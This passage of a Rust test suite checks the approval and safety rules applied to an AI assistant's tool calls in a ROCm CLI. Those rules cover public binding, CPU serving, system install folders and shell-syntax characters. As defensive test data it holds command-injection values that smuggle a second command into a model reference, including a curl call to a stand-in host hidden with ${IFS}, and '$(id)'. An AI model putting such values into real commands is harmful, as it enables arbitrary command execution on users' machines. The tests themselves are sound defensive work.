                    "gpu-box".to_owned(),
                    "m".to_owned(),
                ],
                false,
            ),
            (
                vec!["remote".to_owned(), "attach".to_owned(), "sess".to_owned()],
                false,
            ),
            (
                vec!["remote".to_owned(), "stop".to_owned(), "sess".to_owned()],
                false,
            ),
            // Changes nothing, but it opens an ssh session to a machine the
            // model named, so it is shown to the user first.
            (
                vec![
                    "remote".to_owned(),
                    "doctor".to_owned(),
                    "gpu-box".to_owned(),
                ],
                false,
            ),
            (vec!["comfyui".to_owned(), "install".to_owned()], true),
            (vec!["comfyui".to_owned(), "start".to_owned()], true),
            (vec!["comfyui".to_owned(), "stop".to_owned()], true),
            (vec!["uninstall".to_owned()], true),
            (vec!["setup".to_owned(), "reset".to_owned()], true),
            (
                vec![
                    "runtimes".to_owned(),
                    "uninstall".to_owned(),
                    "old-runtime".to_owned(),
                ],
                true,
            ),
            (
                vec![
                    "runtimes".to_owned(),
                    "remove".to_owned(),
                    "old-runtime".to_owned(),
                ],
                true,
            ),
        ];
        for (args, expects_yes) in mutating {
            let action = chat_rocm_command_action_from_args(args.clone())
                .unwrap_or_else(|err| panic!("{args:?} should classify: {err}"));
            match &action {
                ChatRocmCommandAction::Approval { args, .. } => {
                    assert_eq!(
                        args.iter().any(|arg| arg == "--yes"),
                        expects_yes,
                        "{args:?} disagrees with whether the approval path should \
                         carry --yes"
                    );
                }
                other @ ChatRocmCommandAction::ReadOnly(_) => {
                    panic!("{args:?} should require approval, got {other:?}")
                }
            }
        }
    }

    #[test]
    fn install_sdk_chat_and_mcp_args_approve_the_replacement_for_a_non_interactive_spawn() {
        // The chat/MCP surfaces spawn `rocm` with null stdin, so the consent
        // prompt would refuse with "re-run with
        // `--approve-replacing-active-default`" — a flag the user has no way to
        // supply from chat or the dashboard. Both the chat classifier
        // arm and the MCP tool-args builder must inject the consent so an
        // install over the active default runtime is not silently refused.
        let action = chat_rocm_command_action_from_args(vec![
            "install".to_owned(),
            "sdk".to_owned(),
            "--channel".to_owned(),
            "release".to_owned(),
            // The classifier requires a user-chosen (non-system) install folder.
            "--prefix".to_owned(),
            "/home/tester/rocm-managed".to_owned(),
        ])
        .expect("install sdk classifies");
        let chat_args = match action {
            ChatRocmCommandAction::Approval { args, .. } => args,
            other @ ChatRocmCommandAction::ReadOnly(_) => {
                panic!("install sdk must require approval, got {other:?}")
            }
        };

        // The MCP `install_sdk` tool builds its own argv (it does not route
        // through the classifier above), so it must add the flag independently.
        let call = providers::ChatToolCall {
            id: None,
            name: "install_sdk".to_owned(),
            arguments: serde_json::json!({ "channel": "release", "format": "wheel" }),
        };
        let mcp_args = rocm_chat_tool_requested_args(&call).expect("install_sdk tool builds args");

        for args in [&chat_args, &mcp_args] {
            assert_eq!(
                consents_for_install_sdk_argv(args).replace_active_default,
                therock::SdkInstallConsent::Preapproved(
                    therock::SdkInstallApprovalSource::ApproveReplacingActiveDefault
                ),
                "the spawn must approve replacing the active default, and be credited \
                 to the flag it actually passed rather than to --yes, got {args:?}"
            );
        }
    }

    #[test]
    fn chat_rocm_command_runs_read_only_and_rejects_risky_shapes() {
        let status = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["rocm", "comfy", "status"]
            }),
        };
        validate_chat_tool_call(&status).expect("ComfyUI status should validate");
        assert!(chat_tool_call_is_read_only(&status));
        assert_eq!(
            rocm_chat_tool_requested_command(&status).as_deref(),
            Some("rocm comfyui status")
        );

        let logs = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["comfyui", "logs"]
            }),
        };
        validate_chat_tool_call(&logs).expect("ComfyUI logs should validate");
        assert!(chat_tool_call_is_read_only(&logs));
        assert_eq!(
            rocm_chat_tool_requested_command(&logs).as_deref(),
            Some("rocm comfyui logs")
        );

        let cpu = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "tiny.gguf", "--engine", "vllm", "--device", "cpu"]
            }),
        };
        let error = validate_chat_tool_call(&cpu).unwrap_err().to_string();
        assert!(error.contains("CPU execution"));

        let public_flag = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "tiny.gguf", "--engine", "vllm", "--allow-public-bind", "--managed"]
            }),
        };
        let error = validate_chat_tool_call(&public_flag)
            .unwrap_err()
            .to_string();
        assert!(error.contains("public network binding"));

        let no_port_on_custom_host = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "qwen", "--host", "localhost", "--managed"]
            }),
        };
        let error = validate_chat_tool_call(&no_port_on_custom_host)
            .unwrap_err()
            .to_string();
        assert!(error.contains("explicit `--port"), "{error}");
        validate_chat_tool_call(&providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "qwen", "--host", "localhost", "--port", "8000", "--managed"]
            }),
        })
        .expect("an explicit port on a loopback host is allowed");

        let foreground = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "qwen", "--engine", "vllm", "--foreground"]
            }),
        };
        let error = validate_chat_tool_call(&foreground)
            .unwrap_err()
            .to_string();
        assert!(error.contains("--managed"));

        let shell = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["powershell", "-Command", "whoami"]
            }),
        };
        let error = validate_chat_tool_call(&shell).unwrap_err().to_string();
        assert!(error.contains("unsupported rocm command"));
    }

    /// The `install driver` chat action strips `--yes` in the attached form too,
    /// like the `install sdk` arm: read-only where the command only reports, and
    /// a single bare `--yes` where it installs.
    #[test]
    fn chat_install_driver_strips_a_model_supplied_yes_in_both_forms() {
        for supplied in ["--yes", "--yes=true", "--yes=1", "--yes=false"] {
            let argv = |extra: &str| -> Vec<String> {
                ["install", "driver", "--dry-run", extra]
                    .iter()
                    .map(|arg| (*arg).to_owned())
                    .collect()
            };
            let ChatRocmCommandAction::ReadOnly(args) =
                chat_install_driver_action(argv(supplied), true)
            else {
                panic!("a report-only platform must stay read-only");
            };
            assert_eq!(args, ["install", "driver", "--dry-run"], "{supplied}");

            let ChatRocmCommandAction::Approval { args, .. } =
                chat_install_driver_action(argv(supplied), false)
            else {
                panic!("an installing platform must ask approval");
            };
            assert_eq!(
                args,
                ["install", "driver", "--dry-run", "--yes"],
                "{supplied}"
            );
        }
        let ChatRocmCommandAction::ReadOnly(args) = chat_install_driver_action(
            ["install", "driver", "--yes-not-a-flag"]
                .iter()
                .map(|arg| (*arg).to_owned())
                .collect(),
            true,
        ) else {
            panic!("read-only expected");
        };
        assert!(args.iter().any(|arg| arg == "--yes-not-a-flag"), "{args:?}");
    }

    #[test]
    fn chat_tool_call_rejects_bad_service_and_watcher_suggestions() {
        for (call, expected) in [
            (
                providers::ChatToolCall {
                    id: None,
                    name: "service_logs".to_owned(),
                    arguments: serde_json::json!({ "service_id": "bad/name" }),
                },
                "must not contain path separators",
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "automations".to_owned(),
                    arguments: serde_json::json!({ "event_limit": 1000 }),
                },
                "between 1 and 64",
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "watcher_enable".to_owned(),
                    arguments: serde_json::json!({
                        "watcher": "unknown",
                        "mode": "propose"
                    }),
                },
                "unknown watcher",
            ),
            (
                providers::ChatToolCall {
                    id: None,
                    name: "watcher_disable".to_owned(),
                    arguments: serde_json::json!({
                        "watcher": "server-recover",
                        "mode": "propose"
                    }),
                },
                "cannot set `mode`",
            ),
        ] {
            let error = validate_chat_tool_call(&call).unwrap_err().to_string();
            assert!(error.contains(expected), "unexpected error: {error}");
        }
    }

    #[test]
    fn chat_tool_call_rejects_cpu_and_public_bind_server_requests() {
        let cpu = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "device": "cpu"
            }),
        };
        let error = validate_chat_tool_call(&cpu).unwrap_err().to_string();
        assert!(error.contains("CPU execution"));

        let public = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "host": "0.0.0.0",
                "allow_public_bind": true
            }),
        };
        let error = validate_chat_tool_call(&public).unwrap_err().to_string();
        assert!(error.contains("public network binding"));

        let host = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "host": "0.0.0.0"
            }),
        };
        let error = validate_chat_tool_call(&host).unwrap_err().to_string();
        assert!(error.contains("non-local host"));
    }

    #[test]
    fn chat_tool_call_requires_an_explicit_port_for_non_canonical_loopback_hosts() {
        let no_port = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "host": "localhost"
            }),
        };
        let error = validate_chat_tool_call(&no_port).unwrap_err().to_string();
        assert!(
            error.contains("explicit `port`"),
            "unexpected error: {error}"
        );

        let with_port = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "host": "localhost",
                "port": 11999
            }),
        };
        validate_chat_tool_call(&with_port).expect("explicit port on localhost is allowed");

        let canonical_no_port = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "host": "127.0.0.1"
            }),
        };
        validate_chat_tool_call(&canonical_no_port)
            .expect("automatic port selection still works on the canonical loopback host");
    }

    #[test]
    fn chat_tool_call_rejects_a_malformed_port_instead_of_letting_it_fall_through() {
        // A non-integer `port` must not be treated as "no port supplied" here:
        // the argv builder (`object.get("port").and_then(as_u64)`) would drop
        // it just as silently, so without this check a malformed port on a
        // non-canonical host would sail past validation only to fall through
        // to automatic port selection the host doesn't support.
        let string_port = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "host": "localhost",
                "port": "11999"
            }),
        };
        let error = validate_chat_tool_call(&string_port)
            .unwrap_err()
            .to_string();
        assert!(
            error.contains("must be an integer"),
            "unexpected error: {error}"
        );

        let out_of_range_port = providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({
                "model": "tiny.gguf",
                "engine": "vllm",
                "host": "127.0.0.1",
                "port": 70000
            }),
        };
        let error = validate_chat_tool_call(&out_of_range_port)
            .unwrap_err()
            .to_string();
        assert!(
            error.contains("between 1 and 65535"),
            "unexpected error: {error}"
        );
    }

    #[test]
    fn chat_tool_call_rejects_bad_install_suggestions() {
        for (arguments, expected) in [
            (
                serde_json::json!({ "channel": "stable" }),
                "unsupported TheRock channel",
            ),
            (
                serde_json::json!({ "format": "zip" }),
                "unsupported TheRock install format",
            ),
            (
                serde_json::json!({
                    "prefix": if cfg!(windows) { "C:\\Windows\\rocm" } else { "/opt/rocm" }
                }),
                "cannot request install folder",
            ),
            (
                serde_json::json!({
                    "version": "7.13.0a20260605",
                    "build_date": "2026-06-05"
                }),
                "both `version` and `build_date`",
            ),
            (
                serde_json::json!({ "build_date": "not-a-date" }),
                "build date",
            ),
            (
                serde_json::json!({
                    "format": "tarball",
                    "build_date": "2026-06-05"
                }),
                if cfg!(windows) {
                    "tarball` installs on Windows"
                } else {
                    "specific TheRock wheel versions"
                },
            ),
        ] {
            let call = providers::ChatToolCall {
                id: None,
                name: "install_sdk".to_owned(),
                arguments,
            };
            let error = validate_chat_tool_call(&call).unwrap_err().to_string();
            assert!(error.contains(expected), "unexpected error: {error}");
        }
    }

    /// Guard: every read-only tool the dash side registers must have a home in
    /// the bin's accept-list. A name-only tool (the `doctor` regression caught
    /// in review) would otherwise fail end-to-end as "unsupported ROCm tool"
    /// while passing the dash-side, name-against-itself completeness checks.
    ///
    /// We assert the NAME is accepted — not that empty args validate — so the
    /// check stays hermetic (no real `BinToolExecutor::execute` / live I/O) and
    /// independent of each tool's argument schema.
    #[test]
    fn read_tool_names_are_subset_of_bin_accept_list() {
        for name in rocm_dash_tui::agent::ROCM_READ_TOOL_NAMES {
            let call = providers::ChatToolCall {
                id: None,
                name: name.to_owned(),
                arguments: serde_json::json!({}),
            };
            if let Err(error) = validate_chat_tool_call(&call) {
                let message = error.to_string();
                assert!(
                    !message.contains("unsupported ROCm tool"),
                    "ROCM_READ_TOOL_NAMES advertises `{name}` but the bin rejects \
                     the name as unsupported: {message}"
                );
            }
        }
    }

    #[test]
    fn path_exists_chat_tool_is_read_only() {
        let call = providers::ChatToolCall {
            id: Some("path-check".to_owned()),
            name: "path_exists".to_owned(),
            arguments: serde_json::json!({ "path": "D:\\ROCm\\temp" }),
        };

        validate_chat_tool_call(&call).unwrap();
        assert!(chat_tool_call_is_read_only(&call));
    }

    #[test]
    fn port_status_chat_tool_is_read_only_and_loopback_only() {
        let call = providers::ChatToolCall {
            id: Some("port-check".to_owned()),
            name: "port_status".to_owned(),
            arguments: serde_json::json!({ "host": "127.0.0.1", "port": 8188 }),
        };

        validate_chat_tool_call(&call).unwrap();
        assert!(chat_tool_call_is_read_only(&call));

        let public = providers::ChatToolCall {
            id: Some("public-port-check".to_owned()),
            name: "port_status".to_owned(),
            arguments: serde_json::json!({ "host": "192.168.1.10", "port": 8188 }),
        };
        let error = validate_chat_tool_call(&public).unwrap_err().to_string();
        assert!(error.contains("non-local host"), "{error}");
    }

    /// The same question — "is this a system location?" — also keeps the local
    /// assistant from installing into one, and there the folder arrives as
    /// free-form JSON from a model rather than from a file the user wrote. A
    /// trailing separator is exactly the sort of thing generated text carries,
    /// so the refusal has to survive every spelling here too.
    #[test]
    #[cfg(unix)]
    fn the_assistant_cannot_name_a_system_install_folder_by_respelling_it() {
        let home = rocm_core::runtime_home_dir().expect("a home directory");
        let home = home.display().to_string();
        let spellings = [
            "/usr/".to_owned(),
            "/opt/".to_owned(),
            "//usr".to_owned(),
            "/./opt".to_owned(),
            format!("{home}/../../usr"),
        ];

        let accepted: Vec<String> = spellings
            .into_iter()
            .filter(|text| !chat_install_prefix_is_system(Path::new(text)))
            .collect();

        assert!(
            accepted.is_empty(),
            "accepted as a user install folder: {accepted:?}"
        );
    }

    /// The assistant may not install the SDK into the home folder itself, which
    /// a later uninstall or venv rebuild would remove, and the refusal says
    /// why; a folder inside home is still accepted. Through the shared check
    /// and through the `rocm install sdk` command a model's call goes by.
    #[test]
    fn the_assistant_cannot_install_into_the_home_folder_itself() {
        use crate::test_support::owned_argv;
        let home = rocm_core::runtime_home_dir().expect("a home directory");
        assert_eq!(
            chat_install_prefix_protection(&home),
            Some("your home folder")
        );
        assert_eq!(chat_install_prefix_protection(&home.join("rocm")), None);

        let home_text = home.display().to_string();
        let error = validate_chat_rocm_command_safety(&owned_argv(&[
            "install", "sdk", "--format", "wheel", "--prefix", &home_text,
        ]))
        .expect_err("the home folder as install folder must be refused")
        .to_string();
        assert!(error.contains("it is your home folder"), "{error}");
        let inside = home.join("rocm").display().to_string();
        validate_chat_rocm_command_safety(&owned_argv(&[
            "install", "sdk", "--format", "wheel", "--prefix", &inside,
        ]))
        .expect("a folder inside home is a valid install folder");
    }

    /// The serve safety rules as the chat assistant meets them: every refusal in
    /// the shared table, through the safety check itself and through the two
    /// entry points a model's `rocm_command` call goes by. A refused call yields
    /// no `ChatRocmCommandAction`, so no approval card is built and nothing runs.
    ///
    /// The planner suite (`freeform_planner`) runs the same table.
    #[test]
    fn chat_refuses_each_unsafe_serve_and_proposes_nothing() {
        use crate::test_support::{SERVE_SAFETY_REFUSALS, owned_argv};

        for case in SERVE_SAFETY_REFUSALS {
            let context = format!("{}: {:?}", case.rule, case.args);
            let error = validate_chat_rocm_command_safety(&owned_argv(case.args))
                .expect_err(&context)
                .to_string();
            assert_eq!(error, case.chat_error, "{context}");

            let call = rocm_command_call(case.args);
            let error = chat_rocm_command_action(&call)
                .expect_err(&context)
                .to_string();
            assert_eq!(error, case.chat_error, "{context}");
            let error = validate_chat_tool_call(&call)
                .expect_err(&context)
                .to_string();
            assert_eq!(error, case.chat_error, "{context}");
        }

        // `--foreground` refuses even next to `--managed`. The chat check is the
        // only one that sees this pair; the planner's clap parse refuses it first.
        let error = validate_chat_rocm_command_safety(&owned_argv(
            crate::test_support::SERVE_FOREGROUND_AND_MANAGED,
        ))
        .expect_err("foreground serving is refused even with --managed")
        .to_string();
        assert_eq!(
            error,
            "local assistant must request managed serving with --managed"
        );
    }

    #[test]
    fn chat_proposes_a_safe_serve_for_approval_with_its_argv_unchanged() {
        use crate::test_support::{SERVE_SAFETY_ACCEPTED, owned_argv};

        for args in SERVE_SAFETY_ACCEPTED {
            let argv = owned_argv(args);
            validate_chat_rocm_command_safety(&argv)
                .unwrap_or_else(|error| panic!("{args:?} must pass the safety check: {error}"));
            let action = chat_rocm_command_action(&rocm_command_call(args))
                .unwrap_or_else(|error| panic!("{args:?} must be proposed: {error}"));
            // A serve starts a server, so it is never read-only.
            assert_eq!(
                action,
                ChatRocmCommandAction::Approval {
                    args: argv,
                    pending_title: "Start local model server".to_owned(),
                    command_title: "Serve".to_owned(),
                },
                "{args:?}"
            );
        }
    }

    /// The chat policy also applies `rocm serve`'s port rule, which the planner's
    /// check does not: a loopback host other than `127.0.0.1` needs an explicit
    /// `--port`. Each argv is refused with the exact message and proposes nothing,
    /// and the same argv with a port is accepted (the shared accepted table).
    /// `planner_accepts_a_loopback_host_without_a_port` holds the planner side.
    #[test]
    fn chat_requires_a_port_on_a_loopback_host_other_than_the_default() {
        use crate::test_support::{SERVE_PORT_RULE_CHAT_ONLY, owned_argv};

        for (args, expected) in SERVE_PORT_RULE_CHAT_ONLY {
            let error = validate_chat_rocm_command_safety(&owned_argv(args))
                .expect_err("a non-default host needs a port")
                .to_string();
            assert_eq!(error, *expected, "{args:?}");
            let call = rocm_command_call(args);
            let error = chat_rocm_command_action(&call)
                .expect_err("no approval card for a command the CLI refuses")
                .to_string();
            assert_eq!(error, *expected, "{args:?}");
            let error = validate_chat_tool_call(&call)
                .expect_err("the tool-call entry refuses it too")
                .to_string();
            assert_eq!(error, *expected, "{args:?}");
        }
    }

    /// The rules fire in a fixed order, so an argv that breaks several reports
    /// the first one: public bind, then CPU, then host, then managed.
    #[test]
    fn chat_reports_the_first_broken_serve_rule() {
        use crate::test_support::owned_argv;

        for (args, expected) in [
            (
                &[
                    "serve",
                    "qwen",
                    "--allow-public-bind",
                    "--device",
                    "cpu",
                    "--host",
                    "0.0.0.0",
                    "--foreground",
                ][..],
                "local assistant cannot request public network binding",
            ),
            (
                &[
                    "serve",
                    "qwen",
                    "--device",
                    "cpu",
                    "--host",
                    "0.0.0.0",
                    "--foreground",
                ][..],
                "local assistant cannot request CPU execution; ROCm GPU execution is required",
            ),
            (
                &["serve", "qwen", "--host", "0.0.0.0", "--foreground"][..],
                "local assistant cannot request non-local host `0.0.0.0`",
            ),
            (
                &["serve", "qwen", "--foreground"][..],
                "local assistant must request managed serving with --managed",
            ),
        ] {
            let error = validate_chat_rocm_command_safety(&owned_argv(args))
                .expect_err("unsafe")
                .to_string();
            assert_eq!(error, expected, "{args:?}");
        }
    }

    /// The shared serve check opens every refusal with the actor its caller
    /// names, so each surface keeps saying who it refused.
    #[test]
    fn serve_safety_refusals_open_with_the_actor_the_caller_names() {
        use crate::test_support::{SERVE_SAFETY_REFUSALS, owned_argv};

        for case in SERVE_SAFETY_REFUSALS {
            let error = validate_serve_command_safety(&owned_argv(case.args), "some caller")
                .expect_err(case.rule)
                .to_string();
            assert_eq!(
                error,
                case.chat_error
                    .replacen("local assistant", "some caller", 1),
                "{}: {:?}",
                case.rule,
                case.args
            );
        }
    }

    /// The chat check matches the `serve` word without regard to case, so a
    /// model that writes `SERVE` does not step around the rules.
    #[test]
    fn chat_enforces_the_serve_rules_whatever_the_case_of_the_serve_word() {
        use crate::test_support::owned_argv;

        for word in ["Serve", "SERVE"] {
            let error = validate_chat_rocm_command_safety(&owned_argv(&[
                word,
                "qwen",
                "--device",
                "cpu",
                "--managed",
            ]))
            .expect_err("a CPU serve is refused in any case")
            .to_string();
            assert_eq!(
                error,
                "local assistant cannot request CPU execution; ROCm GPU execution is required"
            );
            validate_chat_rocm_command_safety(&owned_argv(&[word, "qwen", "--managed"]))
                .expect("a managed serve passes in any case");
        }
    }

    fn install_sdk_call(name: &str, prefix: &str) -> providers::ChatToolCall {
        providers::ChatToolCall {
            id: None,
            name: name.to_owned(),
            arguments: serde_json::json!({
                "channel": "release",
                "format": "wheel",
                "prefix": prefix,
            }),
        }
    }

    /// Every character a Windows shell reads as syntax inside a POSIX
    /// single-quoted word, in a value the model chose, is refused on every
    /// surface a model can put an argv on — and the refusal tells the user to
    /// supply the value themselves. The same value from the user passes.
    #[test]
    fn a_model_chosen_value_a_windows_shell_would_read_as_syntax_is_refused() {
        for character in [
            '\'', '\u{2018}', '\u{2019}', '\u{201a}', '\u{201b}', '&', '|', '<', '>', '^', '%',
            '"', '!',
        ] {
            let prefix = format!("/mnt/data/rocm{character}x");
            for tool in ["install_sdk", "install_sdk_dry_run"] {
                let call = install_sdk_call(tool, &prefix);
                // Not a structural problem: the user may use this folder.
                validate_chat_tool_call(&call)
                    .unwrap_or_else(|error| panic!("{tool} {prefix:?}: {error:#}"));
                let error = validate_model_chosen_tool_call(&call)
                    .expect_err(&format!("{tool} accepted a model-chosen {prefix:?}"))
                    .to_string();
                assert!(
                    error.contains(&format!("'{}'", character.escape_default()))
                        && error.is_ascii()
                        && error.contains(
                            "If you meant that value, supply it yourself by running \
                             `rocm install sdk` with it"
                        ),
                    "{tool}: {error}"
                );
            }
            let call = rocm_command_call(&["install", "sdk", "--prefix", &prefix]);
            validate_chat_tool_call(&call).expect("structurally valid");
            let error = validate_model_chosen_tool_call(&call)
                .expect_err(&format!("rocm_command accepted {prefix:?}"))
                .to_string();
            assert!(error.contains("`rocm install sdk`"), "{error}");
        }
    }

    /// The rest of what a POSIX shell treats specially is inert inside single
    /// quotes in POSIX shells and PowerShell and starts nothing in `cmd.exe`,
    /// so it is still accepted from the model, and quoted.
    #[test]
    fn other_shell_special_characters_in_a_model_chosen_value_are_still_quoted() {
        let call = install_sdk_call("install_sdk", "/mnt/data/a;b $(c) `d` e");
        validate_chat_tool_call(&call).expect("valid");
        validate_model_chosen_tool_call(&call).expect("nothing here is live in a Windows shell");
        let request = chat_tool_approval_request(&call, None).expect("accepted");
        assert!(
            request
                .display_command
                .as_deref()
                .is_some_and(|line| line.contains("--prefix '/mnt/data/a;b $(c) `d` e'")),
            "{:?}",
            request.display_command
        );
    }

    /// Tools whose arguments are never rendered into a command line keep
    /// accepting the characters: `path_exists` only probes a path.
    #[test]
    fn a_probe_path_may_hold_an_apostrophe() {
        let probe = providers::ChatToolCall {
            id: None,
            name: "path_exists".to_owned(),
            arguments: serde_json::json!({ "path": "/home/o'brien & co" }),
        };
        validate_chat_tool_call(&probe).expect("valid");
        validate_model_chosen_tool_call(&probe).expect("nothing is rendered to paste");
    }

    /// A model reference built to run a second command when the printed `serve`
    /// line is pasted. `${IFS}` rather than spaces, so a check that looked only
    /// for whitespace leaves it whole.
    const SERVE_INJECTION_MODEL: &str = "qwen;curl${IFS}-s${IFS}https://example.invalid/x";

    fn launch_server_call(model: &str) -> providers::ChatToolCall {
        providers::ChatToolCall {
            id: None,
            name: "launch_server".to_owned(),
            arguments: serde_json::json!({ "model": model, "host": "127.0.0.1" }),
        }
    }

    #[test]
    fn a_model_requested_serve_reference_outside_the_charset_is_refused() {
        for model in [
            SERVE_INJECTION_MODEL,
            "qwen$(id)",
            "qwen`id`",
            "my model",
            "--allow-public-bind",
            "qwen=x",
        ] {
            let error = validate_model_chosen_tool_call(&launch_server_call(model))
                .expect_err(&format!("launch_server accepted {model:?}"))
                .to_string();
            // `--allow-public-bind` renders as an option, leaving no model.
            assert!(
                (error.contains("only letters, digits") || error.contains("0 model references"))
                    && error.contains("Nothing was changed")
                    && error.contains("run `rocm serve` yourself"),
                "{model:?}: {error}"
            );
        }
        // The generic tool reaches `serve` too, and is held to the same rule,
        // attached option values included.
        for args in [
            vec!["serve", SERVE_INJECTION_MODEL, "--managed"],
            vec!["serve", "qwen", "--managed", "--engine=vllm;id"],
            vec!["serve", "qwen", "--managed", "--runtime-id", "a b"],
        ] {
            let error = validate_model_chosen_tool_call(&rocm_command_call(&args))
                .expect_err(&format!("{args:?}"))
                .to_string();
            assert!(error.contains("only letters, digits"), "{args:?}: {error}");
        }
    }

    #[test]
    fn ordinary_model_references_are_still_servable() {
        for model in [
            "qwen",
            "qwen2.5-7b-instruct",
            "Qwen/Qwen2.5-7B-Instruct",
            "qwen2.5:7b",
            "unsloth/Qwen3-4B-GGUF:Q4_K_M",
            "repo@main",
            "/models/a.gguf",
            "C:\\models\\a.gguf",
        ] {
            let call = launch_server_call(model);
            validate_chat_tool_call(&call).expect("valid");
            validate_model_chosen_tool_call(&call)
                .unwrap_or_else(|error| panic!("{model:?} must be servable: {error:#}"));
        }
        let call = rocm_command_call(&[
            "serve",
            "Qwen/Qwen2.5-7B-Instruct",
            "--managed",
            "--engine",
            "vllm",
            "--port",
            "8001",
            "--host=127.0.0.1",
        ]);
        validate_model_chosen_tool_call(&call).expect("an ordinary serve line is accepted");
    }

    #[test]
    fn a_refusal_names_only_the_subcommand_never_a_model_value() {
        use crate::test_support::owned_argv;

        assert_eq!(
            command_head(&owned_argv(&["install", "sdk", "--prefix", "x"])),
            "rocm install sdk"
        );
        assert_eq!(
            command_head(&owned_argv(&["serve", "qwen", "--managed"])),
            "rocm serve"
        );
        assert_eq!(
            command_head(&owned_argv(&["engines", "install", "vllm"])),
            "rocm engines install"
        );
        assert_eq!(
            command_head(&owned_argv(&["update", "--apply"])),
            "rocm update"
        );
        assert_eq!(command_head(&owned_argv(&["x&y", "sdk"])), "rocm");
        // A second word is kept only if it is a subcommand of the first, so
        // the command named always exists.
        assert_eq!(
            command_head(&owned_argv(&["config", "bogus", "x&"])),
            "rocm config"
        );
        assert_eq!(
            command_head(&owned_argv(&["engines", "qwen", "a&b"])),
            "rocm engines"
        );
    }

    /// One minimal call per tool that may render a command line, as the
    /// approval card does, and one per tool that renders none.
    fn rendering_tool_calls() -> Vec<providers::ChatToolCall> {
        let call = |name: &str, arguments: serde_json::Value| providers::ChatToolCall {
            id: None,
            name: name.to_owned(),
            arguments,
        };
        vec![
            install_sdk_call("install_sdk", "/mnt/data/rocm"),
            install_sdk_call("install_sdk_dry_run", "/mnt/data/rocm"),
            call("install_engine", serde_json::json!({ "engine": "vllm" })),
            launch_server_call("qwen"),
            call("stop_server", serde_json::json!({ "service_id": "svc-1" })),
            call(
                "watcher_enable",
                serde_json::json!({ "watcher": "server-recover" }),
            ),
            call(
                "watcher_disable",
                serde_json::json!({ "watcher": "server-recover" }),
            ),
            rocm_command_call(&["serve", "qwen", "--managed"]),
        ]
    }

    /// Completeness, so dropping a tool from the check cannot pass unnoticed:
    /// every call whose approval card shows a command line is checked on that
    /// argv, and a tool that shows none is not.
    #[test]
    fn every_tool_that_shows_a_command_line_is_checked_on_it() {
        for call in rendering_tool_calls() {
            let argv = model_rendered_argv(&call)
                .unwrap_or_else(|error| panic!("{}: {error:#}", call.name))
                .unwrap_or_else(|| panic!("{} shows a command but is not checked", call.name));
            assert!(!argv.is_empty(), "{}", call.name);
            if call.name != "install_sdk_dry_run" {
                let approval = chat_tool_approval_request(&call, None)
                    .unwrap_or_else(|error| panic!("{}: {error:#}", call.name));
                let shown = approval.display_command.expect("a command line is shown");
                for arg in &argv {
                    assert!(
                        shown.contains(&crate::shell_quote::shell_quote(arg)),
                        "{}: {arg:?} is checked but not in {shown:?}",
                        call.name
                    );
                }
            }
        }
        for name in [
            "path_exists",
            "natural_language_plan",
            "examine",
            "services",
        ] {
            let call = providers::ChatToolCall {
                id: None,
                name: name.to_owned(),
                arguments: serde_json::json!({ "path": "/tmp", "request": "x" }),
            };
            assert_eq!(
                model_rendered_argv(&call).expect("no argv to build"),
                None,
                "{name}"
            );
        }
    }

    /// Each value the approval card renders is checked, field by field: a
    /// check that read only `model` or only `prefix` would leave the rest.
    #[test]
    fn every_rendered_field_of_a_model_call_is_checked() {
        let engine = providers::ChatToolCall {
            id: None,
            name: "install_engine".to_owned(),
            arguments: serde_json::json!({ "engine": "vllm&next" }),
        };
        validate_chat_tool_call(&engine).expect("structurally valid");
        assert!(validate_model_chosen_tool_call(&engine).is_err());
        let engine_runtime = providers::ChatToolCall {
            id: None,
            name: "install_engine".to_owned(),
            arguments: serde_json::json!({ "engine": "vllm", "runtime_id": "r|x" }),
        };
        assert!(validate_model_chosen_tool_call(&engine_runtime).is_err());
        for (field, value) in [
            ("engine", "vllm;id"),
            ("device", "gpu;id"),
            ("runtime_id", "r;id"),
            ("env_id", "e;id"),
        ] {
            let mut call = launch_server_call("qwen");
            call.arguments[field] = serde_json::json!(value);
            let error = validate_model_chosen_tool_call(&call)
                .expect_err(&format!("launch_server accepted {field}={value:?}"))
                .to_string();
            assert!(error.contains("only letters, digits"), "{field}: {error}");
        }
        for (field, value) in [("version", "7.0&x"), ("prefix", "/mnt/a%b%")] {
            let mut call = install_sdk_call("install_sdk", "/mnt/data/rocm");
            call.arguments[field] = serde_json::json!(value);
            let error = validate_model_chosen_tool_call(&call)
                .expect_err(&format!("install_sdk accepted {field}={value:?}"))
                .to_string();
            assert!(
                error.contains("supply it yourself") || error.contains("version"),
                "{field}: {error}"
